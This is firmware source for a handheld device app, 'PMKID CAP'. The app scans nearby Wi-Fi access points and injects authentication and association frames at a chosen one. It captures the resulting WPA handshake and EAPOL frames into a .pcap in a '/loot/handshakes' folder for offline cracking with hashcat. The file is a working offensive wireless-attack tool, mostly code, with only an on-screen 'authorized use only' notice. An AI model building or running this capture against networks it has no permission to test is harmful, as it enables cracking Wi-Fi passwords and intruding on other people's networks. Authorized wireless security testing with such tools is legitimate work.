#include "app_pmkid.h"
#include "app_common.h"
#include "pmkid.h"
#include <string.h>

struct PmkTarget { uint8_t bssid[6]; char ssid[33]; int channel; int rssi; };
static const int      PMK_MAX = 20;
static const int      PMK_ROWS = 4;
static const uint32_t PMK_RETRY_MS = 3000;
static const int      PMK_MAX_RETRIES = 6;
static const uint32_t PASSIVE_MS_PER_CH = 300;

static PmkTarget pmkCands[PMK_MAX];
static int       pmkCandCount = 0, pmkSel = 0, pmkTop = 0;
static bool      pmkScanning = false;
static bool      pmkCapturing = false;
static PmkTarget pmkTarget;
static File      pmkFile;
static char      pmkPath[48];
static uint32_t  pmkEapolCount = 0, pmkBeaconCount = 0, pmkSaeCount = 0, pmkRetries = 0, pmkLastRetryMs = 0, pmkStartMs = 0;
static String    pmkRecent[4];

static lv_obj_t *pmkScr, *pmkHead, *pmkInfo, *pmkHint;
static lv_obj_t *pmkRowBox[PMK_ROWS], *pmkRowBar[PMK_ROWS], *pmkRowText[PMK_ROWS];
static lv_obj_t *pmkRecentLabel, *pmkNote;

bool pmkIsScanning()
{
    return pmkScanning;
}

void pmkPollScan()
{
    if (!pmkScanning) return;
    int n = WiFi.scanComplete();
    if (n == WIFI_SCAN_RUNNING) return;
    pmkScanning = false;
    pmkCandCount = 0;
    for (int i = 0; i < n && pmkCandCount < PMK_MAX; i++) {
        memcpy(pmkCands[pmkCandCount].bssid, WiFi.BSSID(i), 6);
        String ssid = WiFi.SSID(i);
        strncpy(pmkCands[pmkCandCount].ssid, uiSafe(ssid.length() ? ssid : String("<hidden>")).c_str(), 32);
        pmkCands[pmkCandCount].channel = WiFi.channel(i);
        pmkCands[pmkCandCount].rssi = WiFi.RSSI(i);
        pmkCandCount++;
    }
    WiFi.scanDelete();
}

static void pmkStartTarget(int idx)
{
    pmkTarget = pmkCands[idx];
    if (gpsClockValid()) {
        SD.mkdir("/loot/handshakes");
        snprintf(pmkPath, sizeof(pmkPath), "/loot/handshakes/pmkid-%04u%02u%02u-%02u%02u%02u.pcap",
                 instance.gps.date.year(), instance.gps.date.month(), instance.gps.date.day(),
                 instance.gps.time.hour(), instance.gps.time.minute(), instance.gps.time.second());
    } else {
        SD.mkdir("/loot/handshakes");
        snprintf(pmkPath, sizeof(pmkPath), "/loot/handshakes/pmkid-%lu.pcap", (unsigned long)millis());
    }
    pmkFile = sdOk ? SD.open(pmkPath, FILE_WRITE) : File();
    if (pmkFile) pcapWriteGlobalHeader(pmkFile);

    pmkStartCapture(pmkTarget.bssid, pmkTarget.channel);
    pmkSendAuth(pmkTarget.bssid, pmkTarget.channel);
    if (pmkTargetSecurity().supportsSae) {
        pmkSendSaeCommit(pmkTarget.bssid, pmkTarget.channel);
    }
    pmkSendAssoc(pmkTarget.bssid, pmkTarget.channel, pmkTarget.ssid, 0);
    pmkEapolCount = pmkBeaconCount = pmkSaeCount = 0;
    pmkRetries = 1;
    pmkStartMs = pmkLastRetryMs = millis();
    for (int k = 0; k < 4; k++) pmkRecent[k] = "";
    pmkCapturing = true;
}

static void pmkStopTarget()
{
    pmkStopCapture();
    if (pmkFile) { pmkFile.flush(); pmkFile.close(); pmkFile = File(); }
    pmkCapturing = false;
}

static void pmkUpdateUi()
{
    if (!pmkCapturing) {
        lv_label_set_text(pmkHead, "#" HEX_CYAN " SELECT TARGET#");
        lv_label_set_text(pmkInfo, pmkCandCount ? "#" HEX_DIM " PRESS TO CAPTURE#" : "#" HEX_DIM " SCANNING FOR APS#");
        for (int r = 0; r < PMK_ROWS; r++) {
            int idx = pmkTop + r;
            bool used = idx < pmkCandCount;
            if (used) {
                lv_label_set_text_fmt(pmkRowText[r], "%s  CH%d", pmkCands[idx].ssid, pmkCands[idx].channel);
                lv_obj_set_style_border_opa(pmkRowBox[r], LV_OPA_TRANSP, 0);
            } else {
                lv_label_set_text(pmkRowText[r], "");
                lv_obj_set_style_border_opa(pmkRowBox[r], LV_OPA_TRANSP, 0);
            }
            bool sel = used && idx == pmkSel;
            lv_obj_set_style_bg_opa(pmkRowBox[r], sel ? LV_OPA_40 : LV_OPA_TRANSP, 0);
            lv_obj_set_style_bg_opa(pmkRowBar[r], sel ? LV_OPA_COVER : LV_OPA_TRANSP, 0);
        }
        lv_obj_clear_flag(pmkNote, LV_OBJ_FLAG_HIDDEN);
        lv_obj_add_flag(pmkRecentLabel, LV_OBJ_FLAG_HIDDEN);
        return;
    }

    lv_label_set_text_fmt(pmkHead, "#%s CAPTURING#", HEX_GREEN);
    lv_label_set_text_fmt(pmkInfo,
        "#" HEX_DIM " TARGET# %s\n"
        "#" HEX_DIM " BEACONS# %u   #" HEX_DIM " EAPOL# %u   #" HEX_DIM " SAE# %u\n"
        "#" HEX_DIM " RETRIES# %u/%d   #" HEX_DIM " FILE# %s",
        pmkTarget.ssid, (unsigned)pmkBeaconCount, (unsigned)pmkEapolCount, (unsigned)pmkSaeCount,
        (unsigned)pmkRetries, PMK_MAX_RETRIES, pmkFile ? "OK" : "NONE");
    for (int r = 0; r < PMK_ROWS; r++) {
        lv_label_set_text(pmkRowText[r], "");
        lv_obj_set_style_bg_opa(pmkRowBox[r], LV_OPA_TRANSP, 0);
        lv_obj_set_style_bg_opa(pmkRowBar[r], LV_OPA_TRANSP, 0);
        lv_obj_set_style_border_opa(pmkRowBox[r], LV_OPA_TRANSP, 0);
    }
    lv_obj_add_flag(pmkNote, LV_OBJ_FLAG_HIDDEN);
    lv_obj_clear_flag(pmkRecentLabel, LV_OBJ_FLAG_HIDDEN);
    lv_label_set_text_fmt(pmkRecentLabel, "%s\n%s\n%s\n%s",
        pmkRecent[0].c_str(), pmkRecent[1].c_str(), pmkRecent[2].c_str(), pmkRecent[3].c_str());
}

void pmkBuildUi()
{
    pmkScr = themeNewScreen();
    themeAddBgLeft(pmkScr);

    pmkHead = lv_label_create(pmkScr);
    lv_label_set_recolor(pmkHead, true);
    lv_obj_set_style_text_font(pmkHead, &lv_font_montserrat_20, 0);
    lv_obj_align(pmkHead, LV_ALIGN_TOP_LEFT, 5, 4);
    themeBar(pmkScr, 5, 31, 120, 2, C_CYAN, LV_OPA_COVER);
    themeBar(pmkScr, 125, 31, 120, 1, C_MAG, LV_OPA_50);

    pmkInfo = lv_label_create(pmkScr);
    lv_label_set_recolor(pmkInfo, true);
    lv_obj_set_style_text_font(pmkInfo, &lv_font_montserrat_14, 0);
    lv_obj_set_width(pmkInfo, COL_W);
    lv_obj_align(pmkInfo, LV_ALIGN_TOP_LEFT, 5, 38);

    themeRowList(pmkScr, 5, 102, COL_W - 8, 28, 24, PMK_ROWS, pmkRowBox, pmkRowBar, pmkRowText);

    pmkHint = lv_label_create(pmkScr);
    lv_obj_set_style_text_font(pmkHint, &lv_font_montserrat_12, 0);
    lv_obj_set_style_text_color(pmkHint, lv_color_hex(C_DIM), 0);
    lv_label_set_text(pmkHint, "WHEEL SELECT   PRESS START   S STOP");
    lv_obj_align(pmkHint, LV_ALIGN_BOTTOM_LEFT, 5, -5);

    themeDivider(pmkScr);

    lv_obj_t *panel = lv_obj_create(pmkScr);
    lv_obj_remove_style_all(panel);
    lv_obj_set_size(panel, MAP_W, MAP_H);
    lv_obj_set_pos(panel, MAP_X, 0);
    lv_obj_set_style_bg_color(panel, lv_color_hex(C_PANEL), 0);
    lv_obj_set_style_bg_opa(panel, LV_OPA_COVER, 0);
    lv_obj_set_style_pad_all(panel, 10, 0);

    pmkNote = lv_label_create(panel);
    lv_label_set_recolor(pmkNote, true);
    lv_obj_set_style_text_font(pmkNote, &lv_font_montserrat_14, 0);
    lv_label_set_long_mode(pmkNote, LV_LABEL_LONG_MODE_WRAP);
    lv_obj_set_width(pmkNote, MAP_W - 20);
    lv_label_set_text(pmkNote,
        "#" HEX_CYAN " PMKID / HANDSHAKE#\n\n"
        "Sends an Auth + Association\nRequest to prompt the AP's\n"
        "4-way handshake, saved to\na .pcap for hashcat.\n\n"
        "#" HEX_MAG " AUTHORIZED USE ONLY#\nOnly against an AP you own.");

    pmkRecentLabel = lv_label_create(panel);
    lv_label_set_recolor(pmkRecentLabel, true);
    lv_obj_set_style_text_font(pmkRecentLabel, &lv_font_montserrat_14, 0);
    lv_label_set_long_mode(pmkRecentLabel, LV_LABEL_LONG_MODE_WRAP);
    lv_obj_set_width(pmkRecentLabel, MAP_W - 20);
    lv_obj_add_flag(pmkRecentLabel, LV_OBJ_FLAG_HIDDEN);
}

static void pmkEnter()
{
    pmkCapturing = false;
    pmkCandCount = 0;
    pmkSel = pmkTop = 0;
    lv_screen_load(pmkScr);
    pmkUpdateUi();
}

static void pmkLeave()
{
    if (pmkCapturing) pmkStopTarget();
    if (pmkScanning) { WiFi.scanDelete(); pmkScanning = false; }
}

static bool pmkBack()
{
    if (!pmkCapturing) return false;
    pmkStopTarget();
    pmkUpdateUi();
    return true;
}

static void pmkLoop(char c, int wheel, bool press)
{
    if (!pmkCapturing) {
        if (wheel && pmkCandCount > 0) {
            pmkSel = ((pmkSel + wheel) % pmkCandCount + pmkCandCount) % pmkCandCount;
            if (pmkSel < pmkTop) pmkTop = pmkSel;
            if (pmkSel >= pmkTop + PMK_ROWS) pmkTop = pmkSel - PMK_ROWS + 1;
        }
        if ((press || c == '\n' || c == '\r') && pmkCandCount > 0) {
            pmkStartTarget(pmkSel);
        } else if (!isWifiScanningActive()) {
            WiFi.scanNetworks(true, true, true, PASSIVE_MS_PER_CH);
            pmkScanning = true;
        }
        pmkPollScan();
    } else {
        if (c == 's' || c == 'S') {
            pmkStopTarget();
        } else {
            PmkCapEvent ev;
            while (pmkPoll(ev)) {
                if (ev.isBeacon) {
                    pmkBeaconCount++;
                } else if (ev.isSae) {
                    pmkSaeCount++;
                } else {
                    pmkEapolCount++;
                }
                if (pmkFile) pcapWriteFrame(pmkFile, ev.raw, ev.len);
                for (int k = 3; k > 0; k--) pmkRecent[k] = pmkRecent[k - 1];
                const char *tag = ev.isBeacon ? "#" HEX_DIM " BCN# " : (ev.isSae ? "#" HEX_CYAN " SAE# " : "#" HEX_GREEN " EAPOL# ");
                pmkRecent[0] = String(tag) + String((int)ev.rssi) + " dB";
            }
            if (pmkFile) pmkFile.flush();
            if (pmkRetries < PMK_MAX_RETRIES && millis() - pmkLastRetryMs > PMK_RETRY_MS) {
                pmkSendAuth(pmkTarget.bssid, pmkTarget.channel);
                if (pmkTargetSecurity().supportsSae) {
                    pmkSendSaeCommit(pmkTarget.bssid, pmkTarget.channel);
                }
                pmkSendAssoc(pmkTarget.bssid, pmkTarget.channel, pmkTarget.ssid, pmkRetries);
                pmkRetries++;
                pmkLastRetryMs = millis();
            }
        }
    }

    static uint32_t lastUi = 0;
    if (millis() - lastUi > 250) {
        lastUi = millis();
        pmkUpdateUi();
    }
}

const App appPmkid = {
    "PMKID CAP", "HANDSHAKE CAPTURE",
    "Pick a nearby AP, then injects a single Auth + Association Request (standard WPA2-PSK/CCMP, re-sent a few times) to prompt its 4-way handshake, recording every beacon/EAPOL frame to a .pcap for hcxpcapngtool + hashcat. Only for an AP you own or are authorized to test.",
    pmkEnter, pmkLeave, pmkLoop, pmkBack
};

